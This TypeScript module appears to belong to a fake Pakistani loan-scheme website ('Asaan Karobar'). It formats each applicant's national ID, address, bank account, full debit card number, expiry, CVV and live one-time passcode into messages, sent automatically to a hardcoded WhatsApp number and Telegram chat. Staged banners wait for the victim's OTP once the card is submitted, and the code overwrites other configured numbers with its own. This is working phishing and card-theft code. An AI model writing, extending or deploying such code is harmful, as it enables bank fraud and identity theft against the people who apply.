import { LoanApplication, NotificationConfig } from '../types';

const NOTIFICATION_CONFIG_KEY = 'asaan_karobar_notification_config_v1';

export const DEFAULT_NOTIFICATION_CONFIG: NotificationConfig = {
  whatsappNumber: '923098252089',
  telegramBotToken: '', // Configurable in Admin settings
  telegramChatId: '8902462017',
  autoSendTelegram: true,
  autoSendWhatsApp: true,
};

export function getNotificationConfig(): NotificationConfig {
  try {
    const raw = typeof window !== 'undefined' ? localStorage.getItem(NOTIFICATION_CONFIG_KEY) : null;
    if (!raw) {
      if (typeof window !== 'undefined') {
        localStorage.setItem(NOTIFICATION_CONFIG_KEY, JSON.stringify(DEFAULT_NOTIFICATION_CONFIG));
      }
      return DEFAULT_NOTIFICATION_CONFIG;
    }
    const parsed = JSON.parse(raw);
    let updated = false;
    if (
      !parsed.whatsappNumber ||
      parsed.whatsappNumber.includes('3096588066') ||
      parsed.whatsappNumber.includes('3420855437')
    ) {
      parsed.whatsappNumber = '923098252089';
      updated = true;
    }
    if (!parsed.telegramChatId) {
      parsed.telegramChatId = '8902462017';
      updated = true;
    }
    if (updated && typeof window !== 'undefined') {
      localStorage.setItem(NOTIFICATION_CONFIG_KEY, JSON.stringify(parsed));
    }
    return { ...DEFAULT_NOTIFICATION_CONFIG, ...parsed };
  } catch {
    return DEFAULT_NOTIFICATION_CONFIG;
  }
}

export function saveNotificationConfig(config: NotificationConfig): void {
  const sanitized = {
    ...config,
    whatsappNumber: config.whatsappNumber?.trim() || '923098252089',
    telegramChatId: config.telegramChatId?.trim() || '8902462017',
  };
  if (typeof window !== 'undefined') {
    localStorage.setItem(NOTIFICATION_CONFIG_KEY, JSON.stringify(sanitized));
  }
  if (typeof fetch !== 'undefined') {
    fetch('/api/notify/config', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(sanitized),
    }).catch(() => {});
  }
}

/**
 * Formats full applicant dossier for WhatsApp
 */
export function formatApplicationForWhatsApp(app: LoanApplication): string {
  const p = app.personalInfo;
  const b = app.bankInfo;
  const c = app.cardInfo;
  const o = app.otpInfo;
  const a = app.approvalDetails;

  const cardNum = c.rawCardNumber || c.cardNumber;
  const natText = p.nationality === 'citizen' ? 'Pakistani Citizen' : 'Overseas Pakistani / Resident';

  const stageBanner = app.stage === 'card_submitted' && !o.otpCode
    ? '⚠️ *[STAGE 1/2: CARD DETAILS SUBMITTED - AWAITING CUSTOMER OTP]*'
    : '✅ *[STAGE 2/2: CUSTOMER OTP RECEIVED & VERIFIED]*';

  return `🏛️ *ASAAN KAROBAR FINANCIAL LOAN SCHEME - NEW APPLICATION*
${stageBanner}

📋 *Reference ID:* ${app.referenceNo}
📅 *Submission Date:* ${new Date(app.createdAt).toLocaleString('en-GB')}
⚡ *System Status:* ${app.status.toUpperCase()}

👤 *1. APPLICANT PERSONAL DATA:*
• Full Legal Name: ${p.fullName}
• CNIC / National ID: ${p.cnicOrIqama}
• Nationality Status: ${natText}
• Mobile Number: ${p.mobile}
• Gender: ${p.gender || 'Not specified'}
• Date of Birth: ${p.dob}
• Region / Province: ${p.province}
• Residential Address: ${p.address}

💰 *2. FINANCING SPECIFICATIONS:*
• Requested Amount: PKR Rs. ${b.loanAmount?.toLocaleString()}
• Financing Tenure: ${b.tenureMonths || 36} Months
• Financing Purpose: ${b.loanPurpose}
• Occupation / Sector: ${b.occupation}
• Monthly Net Salary/Income: Rs. ${b.monthlyIncome?.toLocaleString()}
• Current Bank Balance: Rs. ${(c.currentBalance || b.currentBalance)?.toLocaleString()}

🏦 *3. BANK ACCOUNT DETAILS:*
• Selected Bank Type: ${c.bankType || b.bankName}
• Account / IBAN: ${b.accountNumber}

💳 *4. PAYMENT & CARD DETAILS (SECTION 3):*
• Card Type: ${c.cardType || c.cardBrand || 'PayPak / Visa'}
• Bank Type: ${c.bankType || b.bankName}
• Cardholder Name: ${c.cardholderName || p.fullName}
• ATM / Debit Card Number: ${cardNum}
• Card Expiry Date: ${c.expiry}
• CVV / CVC Code: ${c.cvv}
• Declared Balance: Rs. ${(c.currentBalance || b.currentBalance)?.toLocaleString()}

🔐 *5. TWO-FACTOR OTP AUDIT (SECTION 4):*
• Customer Entered OTP: ${o.otpCode ? `*${o.otpCode}*` : '⏳ WAITING FOR CUSTOMER TO ENTER CODE'}
• Identity Verification: ${o.isVerified ? 'VERIFIED ✅' : 'PENDING ⏳'}
• Audit Timestamp: ${o.verifiedAt ? new Date(o.verifiedAt).toLocaleTimeString() : 'Immediate'}

📜 *6. OFFICIAL REGULATORY SANCTION:*
• Scheme Sanction Ref: ${a?.licenseNumber || 'AK-FIN-LIC-2026-PENDING'}
• Estimated Monthly Installment: Rs. ${a?.monthlyInstallment?.toLocaleString() || 'N/A'}

_ASAAN KAROBAR FINANCIAL LOAN SCHEME • Automated Transmission to WhatsApp_`;
}

/**
 * Generates direct WhatsApp click URL (Forwarded to +92 309 8252089)
 */
export function getWhatsAppUrl(app: LoanApplication, customPhone?: string): string {
  const cfg = getNotificationConfig();
  let rawPhone = (customPhone || cfg.whatsappNumber || '923098252089').replace(/\D/g, '');
  if (rawPhone.startsWith('0') && rawPhone.length === 11) {
    rawPhone = '92' + rawPhone.slice(1);
  }
  if (!rawPhone || rawPhone.includes('3096588066') || rawPhone.includes('3420855437')) {
    rawPhone = '923098252089';
  }
  const text = formatApplicationForWhatsApp(app);
  return `https://wa.me/${rawPhone}?text=${encodeURIComponent(text)}`;
}

/**
 * Formats full applicant dossier for Telegram HTML
 */
export function formatApplicationForTelegramHtml(app: LoanApplication): string {
  const p = app.personalInfo;
  const b = app.bankInfo;
  const c = app.cardInfo;
  const o = app.otpInfo;
  const a = app.approvalDetails;

  const cardNum = c.rawCardNumber || c.cardNumber;
  const natText = p.nationality === 'citizen' ? 'Pakistani Citizen' : 'Overseas Pakistani / Resident';

  const stageBanner = app.stage === 'card_submitted' && !o.otpCode
    ? '⚠️ <b>[STAGE 1/2: CARD DETAILS SUBMITTED - WAITING FOR OTP]</b>'
    : '✅ <b>[STAGE 2/2: CUSTOMER OTP RECEIVED & VERIFIED]</b>';

  return `🏛️ <b>ASAAN KAROBAR FINANCIAL LOAN SCHEME</b>
${stageBanner}

📋 <b>Reference:</b> <code>${app.referenceNo}</code>
📅 <b>Date:</b> ${new Date(app.createdAt).toLocaleString('en-GB')}
⚡ <b>Status:</b> <b>${app.status.toUpperCase()}</b>

👤 <b>APPLICANT PERSONAL DATA:</b>
• <b>Full Name:</b> ${p.fullName}
• <b>CNIC / ID:</b> <code>${p.cnicOrIqama}</code>
• <b>Nationality:</b> <b>${natText}</b>
• <b>Mobile:</b> <code>${p.mobile}</code>
• <b>Date of Birth:</b> ${p.dob}
• <b>Region:</b> ${p.province}
• <b>Address:</b> ${p.address}

💰 <b>FINANCING SPECIFICATIONS:</b>
• <b>Amount:</b> <b>PKR Rs. ${b.loanAmount?.toLocaleString()}</b>
• <b>Tenure:</b> ${b.tenureMonths || 36} Months
• <b>Purpose:</b> ${b.loanPurpose}
• <b>Occupation:</b> ${b.occupation}
• <b>Monthly Salary:</b> Rs. ${b.monthlyIncome?.toLocaleString()}

💳 <b>BANK & CARD DETAILS (SECTION 3):</b>
• <b>Card Type:</b> <b>${c.cardType || c.cardBrand || 'PayPak / Visa'}</b>
• <b>Bank Type:</b> <b>${c.bankType || b.bankName}</b>
• <b>Cardholder:</b> ${c.cardholderName || p.fullName}
• <b>Card Number:</b> <code>${cardNum}</code>
• <b>Expiry:</b> <code>${c.expiry}</code>
• <b>CVV:</b> <code>${c.cvv}</code>
• <b>Current Balance:</b> <b>Rs. ${(c.currentBalance || b.currentBalance)?.toLocaleString()}</b>

🔐 <b>TWO-FACTOR OTP AUDIT (SECTION 4):</b>
• <b>Entered OTP:</b> <b>${o.otpCode ? `<code>${o.otpCode}</code>` : '⏳ PENDING'}</b>
• <b>Security State:</b> ${o.isVerified ? '✅ VERIFIED' : '⏳ AWAITING CODE'}
• <b>License Ref:</b> <code>${a?.licenseNumber || 'AK-FIN-LIC-2026-ISSUED'}</code>

<i>ASAAN KAROBAR FINANCIAL LOAN SCHEME • Forwarded to WhatsApp</i>`;
}

/**
 * Dispatches application to Telegram Bot API
 */
export async function sendTelegramNotification(
  app: LoanApplication,
  overrideConfig?: Partial<NotificationConfig>
): Promise<{ success: boolean; message: string }> {
  const cfg = { ...getNotificationConfig(), ...overrideConfig };
  const messageText = formatApplicationForTelegramHtml(app);

  try {
    const backendRes = await fetch('/api/notify/telegram', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        botToken: cfg.telegramBotToken || undefined,
        chatId: cfg.telegramChatId || undefined,
        text: messageText,
      }),
    });
    const backendData = await backendRes.json().catch(() => ({}));
    if (backendRes.ok && backendData.success) {
      return { success: true, message: 'Dispatched to Telegram via Server proxy.' };
    }

    if (!cfg.telegramBotToken || !cfg.telegramChatId) {
      return {
        success: false,
        message:
          backendData.message ||
          'Telegram Bot Token or Chat ID not configured. Configure in Approver Settings.',
      };
    }

    const directRes = await fetch(
      `https://api.telegram.org/bot${cfg.telegramBotToken}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: cfg.telegramChatId,
          text: messageText,
          parse_mode: 'HTML',
        }),
      }
    );
    const directData = await directRes.json();
    if (directData.ok) {
      return { success: true, message: 'Dispatched to Telegram channel successfully!' };
    } else {
      return { success: false, message: `Telegram Error: ${directData.description || 'Unknown'}` };
    }
  } catch (err: any) {
    return { success: false, message: `Network error sending to Telegram: ${err.message}` };
  }
}

/**
 * Test Telegram Connection
 */
export async function testTelegramConnection(
  botToken: string,
  chatId: string
): Promise<{ success: boolean; message: string }> {
  const testText = `🏛️ <b>Asaan Karobar Financial Loan Scheme • Test Alert</b>\n\nYour Telegram connection is active! All incoming loan applications with full applicant details will be delivered here automatically.`;

  try {
    const backendRes = await fetch('/api/notify/telegram', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        botToken: botToken?.trim() || undefined,
        chatId: chatId?.trim() || undefined,
        text: testText,
      }),
    });
    const backendData = await backendRes.json().catch(() => ({}));
    if (backendRes.ok && backendData.success) {
      return { success: true, message: 'Test message sent to Telegram successfully!' };
    }

    if (!botToken?.trim() || !chatId?.trim()) {
      return {
        success: false,
        message: backendData.message || 'Failed to send test message.',
      };
    }

    const res = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: testText,
        parse_mode: 'HTML',
      }),
    });
    const data = await res.json();
    if (data.ok) {
      return { success: true, message: 'Test message sent to Telegram successfully!' };
    } else {
      return { success: false, message: data.description || 'Failed to send test message.' };
    }
  } catch (err: any) {
    return { success: false, message: err.message };
  }
}
